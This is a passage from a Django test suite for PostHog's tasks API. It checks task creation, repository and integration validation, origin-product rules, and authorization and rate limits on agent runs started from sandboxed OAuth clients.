            {"description": "Invalid branch", "branch": "", "start_run": True},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertFalse(Task.objects.filter(description="Invalid branch").exists())

    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_create_task_accepts_blank_first_run_message(self, _mock_workflow, _mock_internal_team):
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {"description": "Blank message", "pending_user_message": "   ", "start_run": True},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertIsNotNone(response.json()["latest_run"])

    @parameterized.expand(
        [
            (combined_create, read_target)
            for combined_create in (True, False)
            for read_target in (
                "products.tasks.backend.facade.api._task_run_log_url",
                "products.tasks.backend.models.TaskRun.refresh_from_db",
            )
        ]
    )
    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_response_preserves_run_when_response_hydration_fails(
        self, combined_create, read_target, mock_workflow, _mock_internal_team
    ):
        task = None if combined_create else self.create_task()
        url = "/api/projects/@current/tasks/" if task is None else f"/api/projects/@current/tasks/{task.id}/run/"
        payload = {"description": "Hydration failure", "start_run": True} if combined_create else {}
        with patch(read_target, side_effect=RuntimeError("read unavailable")):
            response = self.client.post(url, payload, format="json")

        self.assertEqual(response.status_code, status.HTTP_201_CREATED if combined_create else status.HTTP_200_OK)
        run = Task.objects.get(id=response.json()["id"]).runs.get()
        self.assertEqual(response.json()["latest_run"]["id"], str(run.id))
        if not combined_create:
            self.assertEqual(response.json()["run"]["id"], str(run.id))
        self.assertNotIn("run_error", response.json())
        mock_workflow.assert_called_once()

    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_interactive_desktop_oauth_can_start_agent_runs(self, _mock_workflow, _mock_internal_team):
        client = self._oauth_client(ARRAY_APP_CLIENT_ID_DEV)
        response = client.post(
            "/api/projects/@current/tasks/",
            {"description": "Desktop task", "start_run": True},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        task = Task.objects.get(id=response.json()["id"])
        task.runs.update(status=TaskRun.Status.COMPLETED)
        response = client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"run_source": "agent"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

    def test_create_task_cannot_start_first_run_outside_internal_team(self):
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {"title": "Delegated task", "description": "Complete the delegated work", "start_run": True},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertFalse(Task.objects.filter(title="Delegated task").exists())

    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    def test_create_task_cannot_start_first_run_when_flag_is_disabled(self, _mock_internal_team):
        self.set_tasks_feature_flag(False)
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {"description": "Disabled run", "start_run": True},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertFalse(Task.objects.filter(description="Disabled run").exists())
        self.mock_feature_flag.assert_any_call(
            "tasks-mcp-agent-run-start",
            self.user.distinct_id,
            groups={"organization": str(self.organization.id), "project": str(self.team.uuid)},
            only_evaluate_locally=False,
            send_feature_flag_events=False,
        )

    def _sandbox_start_count(self, endpoint: str, outcome: str) -> float:
        labels = {"endpoint": endpoint, "outcome": outcome}
        return REGISTRY.get_sample_value("posthog_tasks_sandbox_run_start_total", labels) or 0.0

    def _sandbox_start(self, client: APIClient, path: str, target: Task | None = None, target_id: str | None = None):
        if path == "create":
            return client.post(
                "/api/projects/@current/tasks/", {"description": "Child task", "start_run": True}, format="json"
            )
        assert target is not None
        return client.post(
            f"/api/projects/@current/tasks/{target_id or target.id}/run/",
            {"run_source": "manual", "mode": "interactive"},
            format="json",
        )

    @parameterized.expand(["create", "run"])
    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_sandbox_oauth_starts_agent_run_for_task_owner(self, path, mock_workflow, _mock_internal_team):
        parent = self.create_task()
        parent.create_run(extra_state={"agent_parent_task_id": str(uuid.uuid4())})
        parent.runs.update(status=TaskRun.Status.COMPLETED)
        parent_run = parent.create_run(environment=TaskRun.Environment.CLOUD)
        client = self._sandbox_oauth_client(parent.id, internal_scope=True)
        target = self.create_task(title="Existing task")
        started_before = self._sandbox_start_count(path, "started")

        response = self._sandbox_start(client, path, target)

        self.assertIn(response.status_code, (status.HTTP_200_OK, status.HTTP_201_CREATED), response.json())
        self.assertEqual(self._sandbox_start_count(path, "started"), started_before + 1)
        child = Task.objects.get(id=response.json()["id"])
        run = child.runs.get()
        state = run.state or {}
        self.assertEqual(state["run_source"], "agent")
        self.assertEqual(state["agent_parent_task_id"], str(parent.id))
        self.assertEqual(state["agent_parent_run_id"], str(parent_run.id))
        self.assertEqual(run.mode, "background")
        parent_run.refresh_from_db()
        self.assertEqual((parent_run.state or {})["agent_started_run_count"], 1)
        mock_workflow.assert_called_once()

        # The child is agent-started, so its own sandbox cannot start more runs.
        child_client = self._sandbox_oauth_client(child.id, client_id=ARRAY_APP_CLIENT_ID_US, internal_scope=True)
        response = self._sandbox_start(child_client, path, target)
        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(response.json()["code"], "nested")

    @parameterized.expand(
        [
            (path, case)
            for path in ("create", "run")
            for case in (
                "forwarded",
                "unbound",
                "no_bound_run",
                "other_owner",
                "nested",
                "own_task",
                "own_task_uppercase",
                "not_internal",
            )
            if not (path == "create" and case.startswith("own_task"))
        ]
    )
    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team")
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_sandbox_oauth_cannot_start_agent_run(self, path, case, mock_workflow, mock_internal_team):
        mock_internal_team.return_value = case != "not_internal"
        parent = self.create_task(created_by=self.create_organization_user("owner") if case == "other_owner" else None)
        if case != "no_bound_run":
            parent.create_run(extra_state={"agent_parent_task_id": str(uuid.uuid4())} if case == "nested" else None)
        if case == "forwarded":
            client = self._oauth_client(ARRAY_APP_CLIENT_ID_DEV)
            client.defaults["HTTP_X_POSTHOG_SANDBOX_ORIGIN"] = "1"
        else:
            client = self._sandbox_oauth_client(parent.id, bound=case != "unbound", internal_scope=True)
        target = parent if case.startswith("own_task") else self.create_task(title="Existing task")
        task_count = Task.objects.count()
        target_run_count = target.runs.count()
        expected_code = {
            "nested": "nested",
            "own_task": "nested",
            "own_task_uppercase": "nested",
            "not_internal": None,
        }.get(case, "no_actor")
        refused_before = self._sandbox_start_count(path, expected_code) if expected_code else 0.0

        response = self._sandbox_start(
            client, path, target, target_id=str(target.id).upper() if case == "own_task_uppercase" else None
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        if expected_code is not None:
            self.assertEqual(response.json()["code"], expected_code)
            self.assertEqual(self._sandbox_start_count(path, expected_code), refused_before + 1)
        self.assertEqual(Task.objects.count(), task_count)
        self.assertEqual(target.runs.count(), target_run_count)
        mock_workflow.assert_not_called()

    @parameterized.expand(
        [(path, limit) for path in ("create", "run") for limit in ("agent_run_fanout_cap", "agent_run_rate_limited")]
    )
    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_sandbox_oauth_agent_run_limits(self, path, limit, mock_workflow, _mock_internal_team):
        parent = self.create_task()
        parent_run = parent.create_run(
            extra_state={"agent_started_run_count": 10} if limit == "agent_run_fanout_cap" else None
        )
        client = self._sandbox_oauth_client(parent.id, internal_scope=True)
        target = self.create_task(title="Existing task")
        task_count = Task.objects.count()
        limited_before = self._sandbox_start_count(path, limit)

        with patch(
            "products.tasks.backend.presentation.views.api.consume_token_bucket",
            return_value=BucketDecision(
                allowed=limit != "agent_run_rate_limited", remaining=0, limit=30, retry_after=60, reset=60
            ),
        ):
            response = self._sandbox_start(client, path, target)

        self.assertEqual(response.status_code, status.HTTP_429_TOO_MANY_REQUESTS)
        self.assertEqual(response.json()["code"], limit)
        self.assertEqual(self._sandbox_start_count(path, limit), limited_before + 1)
        self.assertEqual(Task.objects.count(), task_count)
        self.assertFalse(target.runs.exists())
        mock_workflow.assert_not_called()
        parent_run.refresh_from_db()
        expected_count = 10 if limit == "agent_run_fanout_cap" else None
        self.assertEqual((parent_run.state or {}).get("agent_started_run_count"), expected_count)

    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_sandbox_oauth_unavailable_buckets_fail_open_and_count_once(self, mock_workflow, _mock_internal_team):
        parent = self.create_task()
        parent.create_run(environment=TaskRun.Environment.CLOUD)
        client = self._sandbox_oauth_client(parent.id, internal_scope=True)
        target = self.create_task(title="Existing task")
        unavailable_before = self._sandbox_start_count("run", "bucket_unavailable")
        started_before = self._sandbox_start_count("run", "started")

        with patch(
            "products.tasks.backend.presentation.views.api.consume_token_bucket",
            return_value=BucketUnavailable(error="redis down"),
        ):
            response = self._sandbox_start(client, "run", target)

        self.assertEqual(response.status_code, status.HTTP_200_OK, response.json())
        self.assertEqual(self._sandbox_start_count("run", "bucket_unavailable"), unavailable_before + 1)
        self.assertEqual(self._sandbox_start_count("run", "started"), started_before + 1)
        mock_workflow.assert_called_once()

    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    def test_sandbox_oauth_failed_run_start_gives_back_its_fanout_slot(self, _mock_internal_team):
        parent = self.create_task()
        parent_run = parent.create_run(extra_state={"agent_started_run_count": 3})
        client = self._sandbox_oauth_client(parent.id, internal_scope=True)
        target = self.create_task(title="Existing task")

        with patch(
            "products.tasks.backend.presentation.views.api.tasks_facade.run_task",
            return_value=tasks_contracts.TaskRunResult(
                error=tasks_contracts.TaskValidationError(kind="detail", detail="Invalid resume_from_run_id")
            ),
        ):
            response = self._sandbox_start(client, "run", target)

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        parent_run.refresh_from_db()
        self.assertEqual((parent_run.state or {})["agent_started_run_count"], 3)

    @parameterized.expand(
        [(origin, forwarded) for origin in ("user_created", "posthog_ai") for forwarded in (False, True)]
    )
    @patch("products.tasks.backend.facade.api._activate_warm_run")
    def test_sandbox_oauth_cannot_activate_warm_run(self, origin_product, forwarded, mock_activate):
        parent = self.create_task()
        if forwarded:
            client = self._oauth_client(ARRAY_APP_CLIENT_ID_DEV)
            client.defaults["HTTP_X_POSTHOG_SANDBOX_ORIGIN"] = "1"
        else:
            client = self._sandbox_oauth_client(parent.id, internal_scope=True)
        task_count = Task.objects.count()

        response = client.post(
            "/api/projects/@current/tasks/",
            {"description": "Child task", "branch": "main", "origin_product": origin_product},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(Task.objects.count(), task_count)
        mock_activate.assert_not_called()

    @parameterized.expand(
        [
            (action, forwarded)
            for action in ("warm", "warm_resume", "resume_in_cloud", "start", "bootstrap")
            for forwarded in (False, True)
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_sandbox_oauth_cannot_start_indirect_cloud_runs(self, action, forwarded, mock_workflow):
        task = self.create_task()
        run = task.create_run(environment=TaskRun.Environment.CLOUD)
        if forwarded:
            client = self._oauth_client(ARRAY_APP_CLIENT_ID_DEV)
            client.defaults["HTTP_X_POSTHOG_SANDBOX_ORIGIN"] = "1"
        else:
            client = self._sandbox_oauth_client(task.id, internal_scope=True)
        paths = {
            "warm": "/api/projects/@current/tasks/warm/",
            "warm_resume": f"/api/projects/@current/tasks/{task.id}/warm/",
            "resume_in_cloud": f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/resume_in_cloud/",
            "start": f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/start/",
            "bootstrap": f"/api/projects/@current/tasks/{task.id}/runs/",
        }

        payload = {"resume_from_run_id": str(run.id)} if action == "warm_resume" else {}
        if action == "bootstrap":
            payload = {"environment": "cloud"}
        response = client.post(paths[action], payload, format="json")

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(task.runs.count(), 1)
        mock_workflow.assert_not_called()

    @parameterized.expand([False, True])
    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_create_signal_report_run_rejected_before_creation(
        self, restricted_token, mock_workflow, _mock_internal_team
    ):
        from products.signals.backend.models import SignalReport

        report = SignalReport.objects.create(team=self.team)
        client = self._oauth_client(ARRAY_APP_CLIENT_ID_DEV, scope="task:write") if restricted_token else self.client
        task_count = Task.objects.count()
        response = client.post(
            "/api/projects/@current/tasks/",
            {
                "description": "Implement the report",
                "origin_product": "signal_report",
                "signal_report": str(report.id),
                "start_run": True,
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["attr"], "start_run")
        self.assertEqual(Task.objects.count(), task_count)
        mock_workflow.assert_not_called()

    def test_run_endpoint_rejects_malformed_task_id(self):
        response = self.client.post("/api/projects/@current/tasks/not-a-uuid/run/")

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_create_task_with_multiple_repositories(self) -> None:
        integration = Integration.objects.create(
            team=self.team,
            kind="github",
            integration_id="123",
            repository_cache=[
                {"id": 1, "name": "posthog", "full_name": "posthog/posthog"},
                {"id": 2, "name": "code", "full_name": "posthog/code"},
            ],
            repository_cache_updated_at=django_timezone.now(),
        )

        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "Cross-repo task",
                "description": "Update both services",
                "github_integration": integration.id,
                "repositories": ["PostHog/PostHog", "PostHog/Code"],
                "branch": "main",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        task = Task.objects.get(id=response.json()["id"])
        self.assertEqual(task.repositories, ["posthog/posthog", "posthog/code"])
        self.assertEqual(task.create_run().state["repositories"], task.repositories)

        update = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/",
            {"repository": "posthog/posthog"},
            format="json",
        )
        self.assertEqual(update.status_code, status.HTTP_200_OK)
        task.refresh_from_db()
        self.assertEqual(task.repository, "posthog/posthog")
        self.assertEqual(task.repositories, ["posthog/posthog", "posthog/code"])

    def test_create_task_rejects_repository_outside_integration(self):
        integration = Integration.objects.create(
            team=self.team,
            kind="github",
            integration_id="123",
            repository_cache=[{"id": 1, "name": "posthog", "full_name": "posthog/posthog"}],
            repository_cache_updated_at=django_timezone.now(),
        )

        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "Invalid task",
                "github_integration": integration.id,
                "repositories": ["posthog/code"],
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "Invalid legacy task",
                "github_integration": integration.id,
                "repository": "posthog/code",
            },
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    @parameterized.expand(
        [
            ("created", True, False, None, status.HTTP_201_CREATED),
            ("flag_off", False, False, None, status.HTTP_400_BAD_REQUEST),
            ("with_github_integration", True, True, None, status.HTTP_400_BAD_REQUEST),
            (
                "no_push_access",
                True,
                False,
                "The GitLab token can't push to acme/platform/api.",
                status.HTTP_400_BAD_REQUEST,
            ),
        ]
    )
    @patch("products.tasks.backend.facade.api._find_idling_warm_run")
    def test_create_task_in_gitlab_project(
        self,
        _name: str,
        flag_enabled: bool,
        send_github_integration: bool,
        access_error: str | None,
        expected_status: int,
        mock_find_warm_run: MagicMock,
    ) -> None:
        github_integration = Integration.objects.create(team=self.team, kind="github", integration_id="123")
        gitlab_integration = Integration.objects.create(
            team=self.team,
            kind="gitlab",
            integration_id="Acme / Platform / API",
            config={"hostname": "https://gitlab.com"},
            sensitive_config={"access_token": "token123"},
        )
        body: dict[str, Any] = {
            "title": "GitLab task",
            "repository": "Acme/Platform/API",
            "repository_integration": gitlab_integration.id,
            "branch": "main",
        }
        if send_github_integration:
            body["github_integration"] = github_integration.id

        with (
            patch("products.tasks.backend.facade.api.gitlab_tasks_enabled", return_value=flag_enabled),
            patch("products.tasks.backend.facade.api.gitlab_repository_error", return_value=access_error),
        ):
            response = self.client.post("/api/projects/@current/tasks/", body, format="json")

        self.assertEqual(response.status_code, expected_status, response.json())
        if expected_status != status.HTTP_201_CREATED:
            self.assertFalse(Task.objects.filter(title="GitLab task").exists())
            return
        task = Task.objects.get(id=response.json()["id"])
        self.assertEqual(
            (task.repository, task.repository_integration_id, task.github_integration_id),
            ("acme/platform/api", gitlab_integration.id, None),
        )
        self.assertEqual(response.json()["repository_integration"], gitlab_integration.id)
        mock_find_warm_run.assert_not_called()

    @parameterized.expand([("gitlab_to_github", True), ("github_to_gitlab", False)])
    def test_patch_rejects_mixed_repository_providers(self, _name, starts_gitlab):
        github = Integration.objects.create(team=self.team, kind="github", integration_id="123")
        gitlab = Integration.objects.create(team=self.team, kind="gitlab", integration_id="example/repo")
        task = self.create_task()
        task.repository = "example/repo"
        task.repositories = ["example/repo"]
        task.github_integration_id = None if starts_gitlab else github.id
        task.repository_integration_id = gitlab.id if starts_gitlab else None
        task.save(update_fields=["repository", "repositories", "github_integration", "repository_integration_id"])
        payload = {"github_integration": github.id} if starts_gitlab else {"repository_integration": gitlab.id}
        response = self.client.patch(f"/api/projects/@current/tasks/{task.id}/", payload, format="json")
        assert response.status_code == status.HTTP_400_BAD_REQUEST
        task.refresh_from_db()
        assert task.github_integration_id == (None if starts_gitlab else github.id)
        assert task.repository_integration_id == (gitlab.id if starts_gitlab else None)

    def test_create_task_with_pi_runtime(self):
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "New Pi Task",
                "description": "New Description",
                "runtime": Task.Runtime.PI,
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertEqual(response.json()["runtime"], Task.Runtime.PI)
        self.assertEqual(Task.objects.get(id=response.json()["id"]).runtime, Task.Runtime.PI)

    def test_update_task_rejects_runtime_change(self):
        task = self.create_task(runtime=Task.Runtime.ACP)

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/",
            {"runtime": Task.Runtime.PI},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        task.refresh_from_db()
        self.assertEqual(task.runtime, Task.Runtime.ACP)

    def test_create_task_accepts_null_runtime_fields(self):
        # The Code app's cloud-task flows (e.g. Discuss) send the write-only
        # runtime hints as explicit `null` when nothing is selected. `default=None`
        # alone rejects an explicit null ("This field may not be null."), so these
        # fields carry allow_null=True. Regression for that 400.
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "New Task",
                "description": "New Description",
                "repository": "posthog/posthog",
                "runtime_adapter": None,
                "model": None,
                "reasoning_effort": None,
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)

    @parameterized.expand([("empty_string",), ("other_team",)])
    def test_create_task_github_integration_reference(self, case: str) -> None:
        github_integration: int | str = ""
        if case == "other_team":
            other_team = Team.objects.create(organization=self.organization, name="Other team")
            github_integration = Integration.objects.create(team=other_team, kind="github", integration_id="999").id

        response = self.client.post(
            "/api/projects/@current/tasks/",
            {"title": "New Task", "description": "New Description", "github_integration": github_integration},
            format="json",
        )

        if case == "empty_string":
            self.assertEqual(response.status_code, status.HTTP_201_CREATED)
            self.assertIsNone(Task.objects.get(id=response.json()["id"]).github_integration_id)
        else:
            self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
            self.assertEqual(response.json()["attr"], "github_integration")
            self.assertFalse(Task.objects.filter(title="New Task").exists())

    def test_create_task_defaults_origin_product(self):
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "New Task",
                "description": "New Description",
                "repository": "posthog/posthog",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        data = response.json()
        self.assertEqual(data["origin_product"], Task.OriginProduct.USER_CREATED)

        task = Task.objects.get(id=data["id"])
        self.assertEqual(task.origin_product, Task.OriginProduct.USER_CREATED)
        self.assertEqual((task.profile, task.options, task.idempotency_key), ("user", None, None))

    def test_create_task_with_hogdesk_origin_product(self):
        # HogDesk creates Code tasks from a support ticket's Code chat with this
        # origin. Ensure the value round-trips through the API — the serializer
        # validates origin_product against OriginProduct.choices and 400s an
        # unknown value, so this is the regression that guards the enum addition.
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "New Task",
                "description": "New Description",
                "origin_product": "hogdesk",
                "repository": "posthog/posthog",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        data = response.json()
        self.assertEqual(data["origin_product"], Task.OriginProduct.HOGDESK)

        task = Task.objects.get(id=data["id"])
        self.assertEqual(task.origin_product, Task.OriginProduct.HOGDESK)

    def test_create_task_with_posthog_ai_origin_product(self):
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "New PostHog AI task",
                "description": "Created from the PostHog AI task tracker",
                "origin_product": Task.OriginProduct.POSTHOG_AI,
                "repository": "posthog/posthog",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        task = Task.objects.get(id=response.json()["id"])
        self.assertEqual(task.origin_product, Task.OriginProduct.POSTHOG_AI)

    @parameterized.expand(
        [
            (Task.OriginProduct.IMAGE_BUILDER,),
            (Task.OriginProduct.EXPERIMENTS,),
            (Task.OriginProduct.SIGNALS_SCOUT,),
            (Task.OriginProduct.SUPPORT_REPLY,),
            (Task.OriginProduct.ONBOARDING,),
            (Task.OriginProduct.SIGNALS_CHAT,),
            (Task.OriginProduct.TASK_ANALYSIS,),
            (Task.OriginProduct.REVIEW_HOG,),
            (Task.OriginProduct.SLACK,),
            (Task.OriginProduct.SPACE_SETUP,),
            (Task.OriginProduct.BUSINESS_KNOWLEDGE,),
            (Task.OriginProduct.METRICS_IMPORT,),
            (Task.OriginProduct.CONTEXT_LAYER,),
            (Task.OriginProduct.FEATURE_FLAGS,),
        ]
    )
    def test_create_task_rejects_server_created_origin(self, origin_product: Task.OriginProduct):
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "New Task",
                "description": "New Description",
                "origin_product": origin_product,
                "repository": "posthog/posthog",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def test_create_signal_report_origin_requires_report(self):
        # A report-less signal_report origin would mint an interactive Signals run that skips the
        # per-report cap; the serializer must reject it (mirror of the internal/reserved bypasses).
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "New Task",
                "description": "New Description",
                "origin_product": "signal_report",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["attr"], "signal_report")

    def test_create_task_with_github_user_integration(self):
        user_integration = _grant_user_github_access(self.user)

        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "New Task",
                "description": "New Description",
                "origin_product": "user_created",
                "repository": "posthog/posthog",
                "github_user_integration": str(user_integration.id),
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        data = response.json()
        self.assertEqual(data["github_user_integration"], str(user_integration.id))

        task = Task.objects.get(id=data["id"])
        self.assertEqual(task.github_user_integration_id, user_integration.id)

    def test_create_and_run_slack_task_uses_user_github_integration(self):
        user_integration = _grant_user_github_access(self.user)
        user_integration.repository_cache = [{"id": 1, "name": "posthog", "full_name": "posthog/posthog"}]
        user_integration.repository_cache_updated_at = django_timezone.now()
        user_integration.save(update_fields=["repository_cache", "repository_cache_updated_at"])
        Integration.objects.create(team=self.team, kind="github", integration_id="12345", config={})

        task = Task.create_and_run(
            team=self.team,
            title="Slack task",
            description="Created from Slack",
            profile=SLACK_PROFILE,
            user_id=self.user.id,
            repository="posthog/posthog",
            create_pr=True,
            mode="interactive",
            start_workflow=False,
        )

        self.assertEqual(task.origin_product, Task.OriginProduct.SLACK)
        self.assertEqual(task.github_user_integration_id, user_integration.id)
        assert task.latest_run is not None
        self.assertEqual(task.latest_run.state["pr_authorship_mode"], "user")

    def test_create_task_rejects_github_user_integration_for_other_user(self):
        other_user = self.create_organization_user()
        user_integration = _grant_user_github_access(other_user)

        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "New Task",
                "description": "New Description",
                "origin_product": "user_created",
                "repository": "posthog/posthog",
                "github_user_integration": str(user_integration.id),
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["attr"], "github_user_integration")

    def test_create_task_with_signal_report_same_team(self):
        from products.signals.backend.models import SignalReport, SignalReportTask
        from products.signals.backend.task_run_artefacts import TASK_RUN_TYPE_IMPLEMENTATION, signals_task_ids

        report = SignalReport.objects.create(team=self.team)
        with patch(
            "products.tasks.backend.logic.repo_selection.cascade.cascade_select_repository", return_value="acme/web"
        ):
            response = self.client.post(
                "/api/projects/@current/tasks/",
                {
                    "title": "Signal Task",
                    "description": "From a signal report",
                    "origin_product": "signal_report",
                    "signal_report": str(report.id),
                    "signal_report_task_relationship": "implementation",
                },
                format="json",
            )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        data = response.json()
        self.assertEqual(data["signal_report"], str(report.id))
        task = Task.objects.get(id=data["id"])
        self.assertEqual(
            (task.signal_report_id, task.source_kind, task.source_id), (report.id, "signal_report", str(report.id))
        )
        # A manual "start implementation" records the implementation task_run artefact (the
        # task↔report association and work-log entry) and writes the legacy SignalReportTask gate
        # row that blocks the auto-start pipeline from double-starting.
        self.assertEqual(signals_task_ids(report_id=str(report.id), type=TASK_RUN_TYPE_IMPLEMENTATION), [data["id"]])
        self.assertTrue(
            SignalReportTask.objects.filter(
                report=report, task_id=data["id"], relationship=TASK_RUN_TYPE_IMPLEMENTATION
            ).exists()
        )

    @parameterized.expand(
        [
            # no artefact yet → cascade picks the team's only connected repo, so "Create PR" works
            # without the client pre-selecting one
            ("no_selection", False, None, "acme/web"),
            # a persisted selection wins over the cascade, even when it names another repo
            ("persisted_repo", True, "acme/api", "acme/api"),
            # a scout's no-repo selection is not authoritative for a human "Create PR" click, so it
            # falls through to the cascade rather than making a task that can never push
            ("persisted_no_repo", True, None, "acme/web"),
            ("pilot_without_access", True, "example/app", None, True, False),
            ("pilot_with_access", True, "example/app", "example/app", True, True),
            ("pilot_temporary_failure", True, "example/app", None, True, True, True),
            ("selected_repo_nondefault_account", True, "example/app", "example/app", False, True, False, True),
        ]
    )
    def test_create_signal_report_task_resolves_repository_when_none_provided(
        self,
        _name,
        has_artefact,
        persisted_repository,
        expected_repository,
        pilot=False,
        repository_available=True,
        temporary_failure=False,
        nondefault_account=False,
    ):
        from products.signals.backend.github_optional import RepositoryAccessTemporarilyUnavailable
        from products.signals.backend.models import SignalReport, SignalReportArtefact

        if nondefault_account:
            Integration.objects.create(
                team=self.team,
                kind="github",
                integration_id="gh-default",
                config={"installation_id": "gh-default", "account": {"type": "Organization"}},
                repository_cache=[{"full_name": "example/other", "name": "other", "id": 2}],
                repository_cache_updated_at=django_timezone.now(),
            )
        integration = Integration.objects.create(
            team=self.team,
            kind="github",
            integration_id="gh-cascade",
            config={"installation_id": "gh-cascade", "account": {"type": "User"}},
            sensitive_config={},
            repository_cache=[{"full_name": "acme/web", "name": "web", "id": 1}],
            repository_cache_updated_at=django_timezone.now(),
        )
        if pilot:
            Integration.objects.create(
                team=self.team,
                kind="github",
                integration_id="gh-other",
                config={"installation_id": "gh-other", "account": {"type": "Organization"}},
                repository_cache=[{"full_name": "example/other", "name": "other", "id": 2}],
                repository_cache_updated_at=django_timezone.now(),
            )
        report = SignalReport.objects.create(team=self.team)
        if has_artefact:
            SignalReportArtefact.objects.create(
                team=self.team,
                report=report,
                type=SignalReportArtefact.ArtefactType.REPO_SELECTION,
                content=RepoSelectionResult(repository=persisted_repository, reason="test").model_dump_json(),
            )

        with (
            patch("products.signals.backend.facade.github_optional.github_optional_pilot_enabled", return_value=pilot),
            patch(
                "products.signals.backend.facade.github_optional.pilot_repository_integration_id",
                return_value=integration.id if repository_available else None,
                side_effect=RepositoryAccessTemporarilyUnavailable(wait=30) if temporary_failure else None,
            ),
        ):
            response = self.client.post(
                "/api/projects/@current/tasks/",
                {
                    "title": "Signal Task",
                    "description": "From a signal report",
                    "origin_product": "signal_report",
                    "signal_report": str(report.id),
                },
                format="json",
            )

        if temporary_failure:
            self.assertEqual(response.status_code, status.HTTP_503_SERVICE_UNAVAILABLE)
            self.assertEqual(response.headers["Retry-After"], "30")
            self.assertFalse(Task.objects.filter(signal_report=report).exists())
            return
        if pilot and not repository_available:
            self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
            self.assertFalse(Task.objects.filter(signal_report=report).exists())
            return
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertEqual(response.json()["repository"], expected_repository)
        if pilot or nondefault_account:
            self.assertEqual(Task.objects.get(id=response.json()["id"]).github_integration_id, integration.id)

    @parameterized.expand(
        [
            ("allowed", tasks_access.DesktopAccessDecision.ALLOWED, True),
            ("refused", tasks_access.DesktopAccessDecision.STARTUP_PLAN, False),
            ("unresolvable", DesktopAccessResolutionError("cannot verify"), False),
